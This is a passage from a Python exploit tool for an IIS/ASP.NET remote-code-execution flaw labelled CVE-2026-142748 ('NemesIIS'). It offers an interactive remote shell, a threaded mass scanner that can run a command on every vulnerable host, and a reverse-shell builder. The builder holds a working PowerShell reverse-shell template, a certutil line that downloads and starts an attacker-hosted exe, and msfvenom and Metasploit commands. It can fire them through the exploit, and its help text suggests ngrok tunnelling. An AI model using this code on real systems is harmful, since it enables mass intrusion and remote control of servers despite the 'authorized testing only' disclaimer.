        line = line.strip()
        if re.match(r"^[A-Za-z]:\\", line) or line.startswith("\\\\"):
            return line
    return ""


def _run_remote(args, targets, spawn_body, read_body, command, cwd=""):
    full = command
    if cwd:
        full = 'cd /d "%s" && (%s)' % (cwd, command)
    return _run_once(args, targets, spawn_body, read_body, full)


def cmd_shell(args, pinned=None, verified=False):
    # 'check --shell' hands the check Namespace straight to the shell, so fill
    # in anything the shell path reads but the check parser may not define
    for name, default in (("read_retries", READ_RETRIES_DEFAULT),
                          ("read_delay", READ_DELAY_DEFAULT),
                          ("cwd", None),
                          ("skip_check", False)):
        if not hasattr(args, name):
            setattr(args, name, default)

    colon = needs_colon(args.technique)
    spawn_body = payload_text("spawn", colon=colon)
    read_body = payload_text("read", colon=colon)
    targets = resolve_targets(args)

    if args.dry_run:
        info("--- request 1: spawn ---")
        send_attempt(args, targets[0], args.nonce or "deadbeef",
                     {CMD_HEADER: _build_cmdline("whoami")}, spawn_body,
                     args.technique)
        info("--- request 2: read ---")
        send_attempt(args, targets[0], args.nonce or "deadbeef", {},
                     read_body, args.technique)
        return 0

    if not verified and not getattr(args, "skip_check", False):
        result = probe(args)
        if not result.ok:
            bad("target is not vulnerable (or the landing page wasn't found); "
                "use --skip-check to force the shell anyway")
            return 1
        pinned = result.hit

    targets = _order_targets(targets, pinned)
    cwd = getattr(args, "cwd", None) or ""

    info("shell   : %s" % args.target)
    info("candidate: %s" % (pinned or targets[0]))
    info("type 'help' for the shell menu, 'exit' to quit")
    print()

    _load_history()
    status_code = 0
    try:
        while True:
            try:
                line = input(_shell_prompt(cwd))
            except EOFError:
                print()
                break
            except KeyboardInterrupt:
                print("^C")
                continue

            command = line.strip()
            if not command:
                continue

            low = command.lower()

            if low in ("exit", "quit", "q", "bye"):
                break
            if low in ("help", "?", "menu"):
                for menu_line in SHELL_HELP.splitlines():
                    print(colorize(menu_line, _C.CYAN))
                continue
            if low in ("clear", "cls"):
                os.system("cls" if os.name == "nt" else "clear")
                continue
            if low == "banner":
                banner()
                continue
            if low == "sysinfo":
                command = SYSINFO_CMD
            elif low == "pwd":
                command = "cd"
            elif low == "cd" or low.startswith("cd ") or low.startswith("chdir "):
                parts = command.split(None, 1)
                arg = _resolve_cd(cwd, parts[1].strip().strip('"')
                                  if len(parts) > 1 else "")
                try:
                    _check_remote_command('cd /d "%s" && cd' % arg)
                except ValueError as exc:
                    bad(str(exc))
                    continue
                res = _run_remote(args, targets, spawn_body, read_body,
                                  'cd /d "%s" && cd' % arg, cwd="")
                if res.hit:
                    targets = _order_targets(targets, res.hit)
                new_dir = _extract_path(res.out)
                if res.ok and new_dir and not res.err.strip():
                    cwd = new_dir
                    info("cwd -> %s" % cwd)
                else:
                    bad(res.err.strip() or res.out.strip() or
                        "cd failed (status %s)" % (res.status or "n/a"))
                continue
            elif command.startswith("!"):
                _local_command(args, command[1:].strip())
                continue

            try:
                _check_remote_command(command)
            except ValueError as exc:
                bad(str(exc))
                continue

            res = _run_remote(args, targets, spawn_body, read_body, command, cwd)
            if res.hit:
                targets = _order_targets(targets, res.hit)

            if res.ok:
                if res.out:
                    print(res.out)
                if res.err:
                    sys.stderr.write(res.err + "\n")
            else:
                if res.viable == 0:
                    bad("no candidate reached compilation (last status: %s)"
                        % (res.status or "(no response)"))
                    bad(diagnose(res.status, res.body))
                else:
                    bad("command ran but output was not read back (spawn=%s)"
                        % res.status)
                    bad("%TEMP% may be unwritable, the app pool may be "
                        "recycling, or an EDR blocked the command line.")
            sys.stdout.flush()
    finally:
        _save_history()

    return status_code


def _local_command(args, command):
    if not command:
        bad("usage: !<command>   (runs on THIS machine)")
        return
    info("local: %s" % command)
    try:
        subprocess.call(command, shell=True)
    except (OSError, ValueError) as exc:
        bad("local command failed: %s" % exc)


# ---------------------------------------------------------------------- mass --

def load_target_list(args):
    """Collect targets from --file / --targets / --target, normalised + deduped."""
    raw = []
    path = getattr(args, "file", None)
    if path:
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as fh:
                raw.extend(fh.read().splitlines())
        except OSError as exc:
            raise SystemExit("[!] cannot read target file %s: %s" % (path, exc))

    for chunk in (getattr(args, "targets", None) or []):
        raw.extend(chunk.replace(",", " ").split())
    if getattr(args, "target", None):
        raw.insert(0, args.target)

    scheme = getattr(args, "scheme", "http") or "http"
    out, seen = [], set()
    for line in raw:
        entry = line.split("#", 1)[0].strip()
        if not entry:
            continue
        if "://" not in entry:
            entry = scheme + "://" + entry
        if entry in seen:
            continue
        seen.add(entry)
        out.append(entry)
    return out


def _status_key(result):
    if result.error:
        return "network: " + result.error
    if result.counts:
        return max(result.counts, key=result.counts.get)
    return "(no response)"


def cmd_mass(args):
    targets = load_target_list(args)
    if not targets:
        bad("no targets given - use --file hosts.txt, --targets a,b,c or --target URL")
        return 1

    threads = int(getattr(args, "threads", 10) or 10)
    threads = max(1, min(threads, 50))

    info("targets  : %d" % len(targets))
    info("threads  : %d" % threads)
    info("technique: %s" % args.technique)
    info("timeout  : %.0fs per request" % args.timeout)
    print()

    if args.dry_run:
        check_body = payload_text("check", colon=needs_colon(args.technique))
        for target in targets:
            local = argparse.Namespace(**vars(args))
            local.target = target
            info(target)
            send_attempt(local, resolve_targets(local)[0],
                         args.nonce or "deadbeef", {TOKEN_HEADER: "TOKEN"},
                         check_body, args.technique)
        return 0

    lock = threading.Lock()
    alive = []          # (target, hostname)
    stat = {}

    def work(target):
        local = argparse.Namespace(**vars(args))
        local.target = target
        try:
            res = probe(local, announce=False)
        except (NetError, OSError, ValueError) as exc:
            res = ProbeResult()
            res.error = str(exc).splitlines()[0] or exc.__class__.__name__

        key = _status_key(res)
        with lock:
            if res.ok:
                good("%-42s VULNERABLE  hostname=%s"
                     % (target, colorize(res.hostname, _C.GREEN, _C.BOLD)))
                alive.append((target, res.hostname))
            else:
                info("%-42s %s" % (target, key))
            stat[key] = stat.get(key, 0) + 1
            sys.stdout.flush()
        return res

    results = []
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = [pool.submit(work, target) for target in targets]
        for future in as_completed(futures):
            try:
                results.append(future.result())
            except Exception as exc:  # a worker crash must not kill the scan
                with lock:
                    warn("worker error: %s" % exc)

    print()
    if alive:
        good("%d of %d host(s) vulnerable:" % (len(alive), len(targets)))
        for target, hostname in alive:
            good("  %-42s %s" % (target, hostname))

        path = getattr(args, "vuln_file", "vuln_hosts.txt")
        if path:
            try:
                with open(path, "w", encoding="utf-8") as fh:
                    for target, hostname in alive:
                        fh.write("%s\t%s\n" % (target, hostname))
                good("saved: %s" % path)
            except OSError as exc:
                warn("cannot write %s: %s" % (path, exc))
    else:
        bad("no vulnerable hosts found in %d target(s)" % len(targets))

    if stat:
        print()
        info("status breakdown:")
        for key in sorted(stat, key=lambda k: -stat[k]):
            info("  %4d  %s" % (stat[key], key))

    if alive and getattr(args, "cmd", None):
        print()
        info("running %r on %d vulnerable host(s)" % (args.cmd, len(alive)))
        colon = needs_colon(args.technique)
        spawn_body = payload_text("spawn", colon=colon)
        read_body = payload_text("read", colon=colon)
        for target, hostname in alive:
            local = argparse.Namespace(**vars(args))
            local.target = target
            res = _run_once(local, resolve_targets(local), spawn_body,
                            read_body, args.cmd)
            if res.ok:
                good("%s (%s)" % (target, hostname))
                for line in (res.out or "").splitlines():
                    print("    " + line)
                if res.err.strip():
                    for line in res.err.splitlines():
                        print("    ! " + line)
            else:
                bad("%s (%s) - %s" % (target, hostname,
                                      res.status or "no response"))

    return 0 if alive else 1


# ---------------------------------------------------------------- revshell --

# canonical PowerShell reverse shell; LHOST/LPORT are substituted literally
PS_REVSHELL_TEMPLATE = (
    "$client = New-Object System.Net.Sockets.TCPClient('LHOST',LPORT);"
    "$stream = $client.GetStream();"
    "[byte[]]$bytes = 0..65535|%{0};"
    "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){"
    "$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
    "$sendback = (iex $data 2>&1 | Out-String );"
    "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
    "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
    "$stream.Write($sendbyte,0,$sendbyte.Length);"
    "$stream.Flush()};"
    "$client.Close()"
)


def psh_encoded(lhost, lport, template=None):
    """Build the -EncodedCommand blob (base64 of UTF-16LE script)."""
    script = template or PS_REVSHELL_TEMPLATE
    script = script.replace("LHOST", str(lhost)).replace("LPORT", str(lport))
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def revshell_commands(args):
    """Return (listener_cmd, payload_line, notes) for the chosen style."""
    lhost, lport = args.lhost, args.lport
    style = getattr(args, "style", "b64")

    if style == "b64":
        # start /b matters: the spawn payload does Process.WaitForExit(), so a
        # foreground powershell would hang the IIS request until the shell dies
        line = ("start /b powershell -nop -ep bypass -w hidden -enc "
                + psh_encoded(lhost, lport))
        return ("nc -lvnp %d" % lport, line,
                ["encoded PowerShell: one ASCII token, no quotes - it survives "
                 "the X-C header and the ( ... ) wrapper"])

    if style == "certutil":
        http_port = getattr(args, "http_port", 8000)
        line = ("certutil -urlcache -split -f http://%s:%d/s.exe %%TEMP%%\\s.exe"
                " & start /b %%TEMP%%\\s.exe" % (lhost, http_port))
        return ("nc -lvnp %d" % lport, line,
                ["stage the exe from your box first:",
                 "  msfvenom -p windows/x64/shell_reverse_tcp LHOST=%s LPORT=%d"
                 " -f exe -o s.exe" % (lhost, lport),
                 "  python3 -m http.server %d --directory ." % http_port])

    if style == "msf":
        wd = ("use exploit/multi/script/web_delivery; set target 2; "
              "set payload windows/x64/meterpreter/reverse_tcp; set LHOST %s; "
              "set LPORT %d; run" % (lhost, lport))
        return ("msfconsole -q -x \"use exploit/multi/handler; set payload "
                "windows/x64/meterpreter/reverse_tcp; set LHOST %s; set LPORT %d;"
                " run\"" % (lhost, lport), None,
                ["metasploit generates the one-liner itself - run:",
                 "  msfconsole -q -x \"%s\"" % wd])

    raise ValueError("unknown style %r" % style)


def cmd_revshell(args):
    listener, line, notes = revshell_commands(args)

    info("lhost : %s" % args.lhost)
    info("lport : %d" % args.lport)
    info("style : %s" % getattr(args, "style", "b64"))
    print()

    for note in notes:
        info(note)
    print()

    good("1) start the listener on your box:")
    print("   " + colorize(listener, _C.CYAN, _C.BOLD))
    print()

    if line:
        good("2) paste this into the iis[...]> prompt (or use --fire):")
        print("   " + colorize(line, _C.GREEN, _C.BOLD))
        print()

    if not getattr(args, "fire", False):
        info("add --fire --target http://HOST to send the payload line through "
             "the exploit channel right now")
        return 0

    if not getattr(args, "target", None):
        bad("--fire needs --target")
        return 1
    if not line:
        bad("style %s has no payload line; run the metasploit one-liner by hand"
            % getattr(args, "style", "b64"))
        return 1

    try:
        _check_remote_command(line)
    except ValueError as exc:
        bad("payload line cannot go through the header: %s" % exc)
        return 1

    colon = needs_colon(args.technique)
    spawn_body = payload_text("spawn", colon=colon)
    read_body = payload_text("read", colon=colon)
    targets = resolve_targets(args)

    if args.dry_run:
        info("--- request 1: spawn ---")
        send_attempt(args, targets[0], args.nonce or "deadbeef",
                     {CMD_HEADER: _build_cmdline(line)}, spawn_body,
                     args.technique)
        return 0

    info("firing payload through %s" % args.target)
    result = _run_once(args, targets, spawn_body, read_body, line)
    if result.ok:
        good("payload launched (spawn %s)" % result.status)
        if result.out.strip():
            print(result.out)
        info("your listener should show the connection now")
        return 0

    _report_failure(args, result.status, result.tried, result.viable, result.body)
    return 1


# -------------------------------------------------------------------- help --

HELP_MENU = """\
  USAGE
    python {script} <command> [options]
    python {script} help [command]

  COMMANDS
    check      verify the target is vulnerable (no command execution)
    exec       run one command and print its output
    shell      interactive shell on the target (verified first)
    mass       check many hosts at once (threaded); alias: scan
    revshell   build (and optionally fire) a reverse shell payload
    help       show this menu, or 'help <command>' for one command

  MASS SCAN
    --file/-f PATH       file with one target per line (host, host:port, URL)
    --targets LIST       comma/space separated targets (repeatable)
    --threads/-t N       concurrent workers (default 10, max 50)
    --scheme http|https  scheme added to bare hosts (default http)
    --max-candidates N   try only the first N WinSxS candidates per host
    --vuln-file PATH     write hits here (default vuln_hosts.txt)
    --cmd "..."          run this command on every vulnerable host

  TARGET / TECHNIQUE
    --target URL         target site, e.g. http://192.0.2.10          [required]
    --technique NAME     universal | page | page-cookieless   (default universal)
    --page PATH          existing VB page for the 'page' techniques
    --page-path REL      relative page for universal
    --winsxs DIR         WinSxS dir name (repeatable; skips winsxs.txt)
    --winsxs-file FILE   custom candidate list
    --base-path PATH     virtual dir for sub-applications   (default /)
    --dots N             number of '...' segments          (default 8)
    --max-segment N      http.sys UrlSegmentMaxLength      (default 260)
    --nonce HEX8         fixed 8-char hex nonce (random by default)

  NETWORK
    --timeout SEC        socket timeout                    (default 15.0)
    --proxy host:port    HTTP proxy (HTTPS via CONNECT)
    --verify-tls         verify TLS certificates (off = accept self-signed)

  OUTPUT / UI
    --verbose            dump raw responses
    --dry-run            print request paths, send nothing
    --output FILE        save the transcript to a file
    --no-banner          hide the banner
    --art STYLE          banner art: ascii (default) | braille
    --no-color           disable ANSI colors
    --quiet              results only, no chatter

  EXEC / SHELL
    --cmd "..."          command to run                        (exec only)
    --read-retries N     output read-back retries           (default 3)
    --read-delay SEC     delay between read-backs         (default 0.5)
    --cwd DIR            initial working directory           (shell only)
    --skip-check         don't verify before opening the shell (shell only)
    --shell              drop into the shell when check succeeds (check only)
    --no-shell           never prompt to open the shell      (check only)

  EXAMPLES
    python {script} check --target http://192.0.2.10
    python {script} check --target http://192.0.2.10 --shell
    python {script} exec  --target http://192.0.2.10 --cmd "whoami /all"
    python {script} shell --target http://192.0.2.10 --cwd C:\\Windows\\Temp
    python {script} exec  --target https://192.0.2.10 --technique page \\
                          --page /v.aspx --cmd "hostname"
"""

COMMAND_HELP = {
    "check": """\
  check - verify the target is vulnerable without executing anything.

    python {script} check --target http://192.0.2.10
    python {script} check --target http://192.0.2.10 --technique page-cookieless --page /v.aspx
    python {script} check --target http://192.0.2.10 --winsxs amd64_netfx4-aspnet_webadmin_...

  Sends a marker payload and looks for NEMESIIS-RCE:<token>:<hostname> in the
  response. On a hit, '--shell' enters the interactive shell immediately,
  otherwise it asks (y/N) when run from a terminal.
""",
    "exec": """\
  exec - run ONE command and print its stdout/stderr.

    python {script} exec --target http://192.0.2.10 --cmd "whoami /all"

  Each command costs two requests (spawn + read), so two dynamic
  compilations. Use 'shell' for interactive work; use 'check' for a quiet
  verification that does not execute anything.
""",
    "shell": """\
  shell - interactive shell on the target.

    python {script} shell --target http://192.0.2.10
    python {script} shell --target http://192.0.2.10 --cwd C:\\Windows\\Temp

  Verifies the target first (skip with --skip-check), then gives you an
  'iis[<cwd>]>' prompt. Type 'help' inside the shell for the shell menu.
  'cd' persists between commands, '!<cmd>' runs a command locally.
""",
    "mass": """\
  mass - check many hosts at once (alias: scan).

    python {script} mass -f hosts.txt -t 20
    python {script} mass --targets 10.0.0.5,10.0.0.6,10.0.0.7
    python {script} mass -f hosts.txt -t 20 --cmd "whoami"

  Reads one target per line (bare host, host:port or full URL; '#' comments and
  blank lines are skipped), probes them concurrently, prints one verdict line
  per host and writes the vulnerable ones to vuln_hosts.txt (target<TAB>hostname).
  Exit code is 0 when at least one host is vulnerable.

  A host is only reported VULNERABLE when the marker payload comes back with
  the token echoed - i.e. its ASP.NET page really compiled and ran. Every other
  host gets its most common HTTP status (or the network error) instead.

  --cmd runs that command on each confirmed host afterwards, sequentially.
""",
    "revshell": """\
  revshell - build (and optionally fire) a reverse shell payload.

    python {script} revshell --lhost 10.0.14.5 --lport 4444
    python {script} revshell --lhost 10.0.14.5 --fire --target http://192.0.2.10
    python {script} revshell --lhost 10.0.14.5 --style certutil
    python {script} revshell --lhost 10.0.14.5 --style msf

  Prints the listener command and the payload line. Styles:
    b64       encoded PowerShell (default) - one ASCII token, no quotes, so it
              survives the X-C header and the ( ... ) wrapper. Uses 'start /b'
              because the spawn payload calls Process.WaitForExit(): a
              foreground powershell would block the IIS request until exit.
    certutil  msfvenom exe + certutil download from your HTTP server.
    msf       metasploit web_delivery one-liner (meterpreter).
  --fire sends the payload line through the exploit channel immediately.
  LHOST must be reachable FROM the target: if you are behind NAT, tunnel first
  (ngrok tcp 4444, a VPS, or a port-forward on your router).
""",
    "help": """\
  help - show the option menu.

    python {script} help
    python {script} help shell
""",
}


def _render(text):
    return text.format(script=SCRIPT_NAME)


def print_global_help():
    print(_render(HELP_MENU))


def cmd_help(args):
    topics = [t.lower() for t in (getattr(args, "topic", None) or [])]
    if not topics:
        print(colorize("  COMMAND MENU", _C.CYAN, _C.BOLD))
        print_global_help()
        return 0
    for topic in topics:
        text = COMMAND_HELP.get(topic)
        if text is None:
            bad("unknown command %r - known: %s"
                % (topic, ", ".join(sorted(COMMAND_HELP))))
            continue
        print(colorize("  " + topic.upper(), _C.CYAN, _C.BOLD))
        print(_render(text))
    return 0


# --------------------------------------------------------------------- cli --

def build_parser():
    parser = argparse.ArgumentParser(
        prog=SCRIPT_NAME,
        description="CVE-2026-142748 (NemesIIS) exploit by %s - authorized "
                    "testing only" % AUTHOR,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Run '%s help' for the full option menu.\n\n%s\n"
               % (SCRIPT_NAME, DISCLAIMER),
    )
    parser.add_argument("--version", action="version",
                        version="%s %s by %s" % (SCRIPT_NAME, VERSION, AUTHOR))
    sub = parser.add_subparsers(dest="mode", required=True)

    def ui(p):
        # ui / output flags, shared by every command (help included)
        p.add_argument("--output", metavar="FILE",
                       help="copy the whole transcript into FILE")
        p.add_argument("--no-banner", action="store_true",
                       help="hide the banner")
        p.add_argument("--no-color", action="store_true",
                       help="disable ANSI colors")
        p.add_argument("--quiet", action="store_true",
                       help="suppress [*] chatter")
        p.add_argument("--art", choices=("ascii", "braille"), default=None,
                       help="banner art style: ascii (default, renders "
                            "anywhere) or braille (UTF-8 console only)")

    def common(p, required_target=True):
        p.add_argument("--target", required=required_target,
                       help="target site URL, e.g. http://192.0.2.10")
        p.add_argument("--technique", choices=("universal", "page", "page-cookieless"),
                       default="universal",
                       help="universal = WinSxS page (no existing page needed); "
                            "page = VulnCheck style (needs an existing VB page, "
                            "bounded by maxUrlLength); "
                            "page-cookieless = existing VB page + cookieless "
                            "session (recommended)")
        p.add_argument("--page", help="page for page techniques, e.g. /v.aspx")
        p.add_argument("--page-path", help="relative page path for universal, "
                                           "e.g. Windows/WinSxS/<dir>/default.aspx")
        p.add_argument("--winsxs", action="append", metavar="DIR",
                       help="WinSxS directory name (repeatable); skips the "
                            "candidate file when given")
        p.add_argument("--winsxs-file", metavar="PATH",
                       help="custom candidate list (default: winsxs.txt next "
                            "to the script)")
        p.add_argument("--base-path", default="/",
                       help="application virtual directory, default /")
        p.add_argument("--nonce", help="8-char hex nonce (random by default)")
        p.add_argument("--max-segment", type=int, default=MAX_SEGMENT_DEFAULT,
                       help="http.sys UrlSegmentMaxLength, default 260; raise "
                            "if the target changed the registry value")
        p.add_argument("--dots", type=int, default=DOTS_DEFAULT,
                       help="number of '...' segments, default %d; raise for "
                            "deep webroots (Exchange/SharePoint)" % DOTS_DEFAULT)
        p.add_argument("--timeout", type=float, default=15.0)
        p.add_argument("--verify-tls", action="store_true",
                       help="verify TLS certificates. off by default: works "
                            "against self-signed / IP-mismatched targets")
        p.add_argument("--insecure", action="store_true", help=argparse.SUPPRESS)
        p.add_argument("--proxy", help="HTTP proxy host:port (HTTPS via CONNECT)")
        p.add_argument("--verbose", action="store_true")
        p.add_argument("--dry-run", action="store_true",
                       help="print request paths only")
        p.add_argument("--stop-on-first", action="store_true",
                       help="stop after the first candidate fails")
        ui(p)

    p_check = sub.add_parser("check", help="verify the vulnerability exists")
    common(p_check)
    p_check.add_argument("--shell", action="store_true",
                         help="enter the interactive shell when vulnerable")
    p_check.add_argument("--no-shell", action="store_true",
                         help="never prompt to open the shell")
    p_check.add_argument("--read-retries", type=int, default=READ_RETRIES_DEFAULT,
                         help="output read-back retries, default %d (used by "
                              "--shell)" % READ_RETRIES_DEFAULT)
    p_check.add_argument("--read-delay", type=float, default=READ_DELAY_DEFAULT,
                         help="read-back retry delay in seconds, default %s "
                              "(used by --shell)" % READ_DELAY_DEFAULT)
    p_check.set_defaults(func=cmd_check)

    p_exec = sub.add_parser("exec", help="run a command")
    common(p_exec)
    p_exec.add_argument("--cmd", required=True, help="command to execute")
    p_exec.add_argument("--read-retries", type=int, default=READ_RETRIES_DEFAULT,
                        help="output read-back retries, default %d" % READ_RETRIES_DEFAULT)
    p_exec.add_argument("--read-delay", type=float, default=READ_DELAY_DEFAULT,
                        help="read-back retry delay in seconds, default %s"
                             % READ_DELAY_DEFAULT)
    p_exec.set_defaults(func=cmd_exec)

    p_shell = sub.add_parser("shell", help="interactive shell on the target")
    common(p_shell)
    p_shell.add_argument("--read-retries", type=int, default=READ_RETRIES_DEFAULT,
                         help="output read-back retries, default %d" % READ_RETRIES_DEFAULT)
    p_shell.add_argument("--read-delay", type=float, default=READ_DELAY_DEFAULT,
                         help="read-back retry delay in seconds, default %s"
                              % READ_DELAY_DEFAULT)
    p_shell.add_argument("--cwd", metavar="DIR",
                         help="initial remote working directory")
    p_shell.add_argument("--skip-check", action="store_true",
                         help="skip the vulnerability check before the shell")
    p_shell.set_defaults(func=cmd_shell)

    p_mass = sub.add_parser("mass", aliases=["scan"],
                            help="check many hosts at once (threaded)")
    common(p_mass, required_target=False)
    p_mass.add_argument("--file", "-f", metavar="PATH",
                        help="file with one target per line (host, host:port or URL)")
    p_mass.add_argument("--targets", action="append", metavar="LIST",
                        help="comma/space separated targets (repeatable)")
    p_mass.add_argument("--threads", "-t", type=int, default=10,
                        help="concurrent workers, default 10 (max 50)")
    p_mass.add_argument("--scheme", choices=("http", "https"), default="http",
                        help="scheme for bare host entries, default http")
    p_mass.add_argument("--max-candidates", type=int, default=0, metavar="N",
                        help="try only the first N WinSxS candidates per host "
                             "(default: all)")
    p_mass.add_argument("--vuln-file", metavar="PATH", default="vuln_hosts.txt",
                        help="write vulnerable hosts here (default "
                             "vuln_hosts.txt; '' to disable)")
    p_mass.add_argument("--cmd", help="after the scan, run this command on "
                                      "every vulnerable host")
    p_mass.add_argument("--read-retries", type=int, default=READ_RETRIES_DEFAULT,
                        help="output read-back retries for --cmd, default %d"
                             % READ_RETRIES_DEFAULT)
    p_mass.add_argument("--read-delay", type=float, default=READ_DELAY_DEFAULT,
                        help="read-back retry delay for --cmd, default %s"
                             % READ_DELAY_DEFAULT)
    p_mass.set_defaults(func=cmd_mass)

    p_rev = sub.add_parser("revshell",
                           help="build (and optionally fire) a reverse shell")
    common(p_rev, required_target=False)
    p_rev.add_argument("--lhost", required=True,
                       help="IP/host the target connects back to")
    p_rev.add_argument("--lport", type=int, default=4444,
                       help="listener port, default 4444")
    p_rev.add_argument("--style", choices=("b64", "certutil", "msf"),
                       default="b64",
                       help="b64 = encoded PowerShell (default); certutil = "
                            "staged msfvenom exe; msf = metasploit one-liner")
    p_rev.add_argument("--http-port", type=int, default=8000,
                       help="staging HTTP port for --style certutil, default 8000")
    p_rev.add_argument("--fire", action="store_true",
                       help="send the payload line through the exploit now")
    p_rev.add_argument("--read-retries", type=int, default=READ_RETRIES_DEFAULT,
                       help="output read-back retries, default %d"
                            % READ_RETRIES_DEFAULT)
    p_rev.add_argument("--read-delay", type=float, default=READ_DELAY_DEFAULT,
                       help="read-back retry delay in seconds, default %s"
                            % READ_DELAY_DEFAULT)
    p_rev.set_defaults(func=cmd_revshell)

    p_help = sub.add_parser("help", help="show the command/option menu")
    p_help.add_argument("topic", nargs="*",
                        help="command to describe: check | exec | shell | help")
    ui(p_help)
    p_help.set_defaults(func=cmd_help)

    return parser


def main(argv=None):
    global SHOW_BANNER, QUIET, USE_COLOR, ART_STYLE

    args = build_parser().parse_args(argv)

    _harden_output()

    if getattr(args, "no_banner", False) or getattr(args, "quiet", False):
        SHOW_BANNER = False
    if getattr(args, "quiet", False):
        QUIET = True
    if getattr(args, "no_color", False):
        USE_COLOR = False
    if getattr(args, "art", None):
        ART_STYLE = args.art

    if getattr(args, "output", None):
        try:
            handle = open(args.output, "a", encoding="utf-8")
        except OSError as exc:
            bad("cannot open output file: %s" % exc)
            return 1
        sys.stdout = _Tee(sys.stdout, handle)

    banner()

    if getattr(args, "insecure", False):
        args.verify_tls = False

    if getattr(args, "technique", None) in ("page", "page-cookieless") \
            and not getattr(args, "page", None):
        raise SystemExit("[!] --technique %s requires --page /v.aspx" % args.technique)

    if getattr(args, "nonce", None) and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        raise SystemExit("[!] --nonce must be 8 lowercase hex chars")

    if getattr(args, "max_segment", MAX_SEGMENT_DEFAULT) <= 0:
        raise SystemExit("[!] --max-segment must be a positive integer")

    if getattr(args, "dots", DOTS_DEFAULT) < 0:
        raise SystemExit("[!] --dots must be >= 0")

    try:
        return args.func(args)
    except NetError as exc:
        bad(exc)
        return 1
    except KeyboardInterrupt:
        warn("interrupted")
        return 130
    except OSError as exc:
        bad("system error: %s" % exc)
        return 1


if __name__ == "__main__":
    sys.exit(main())
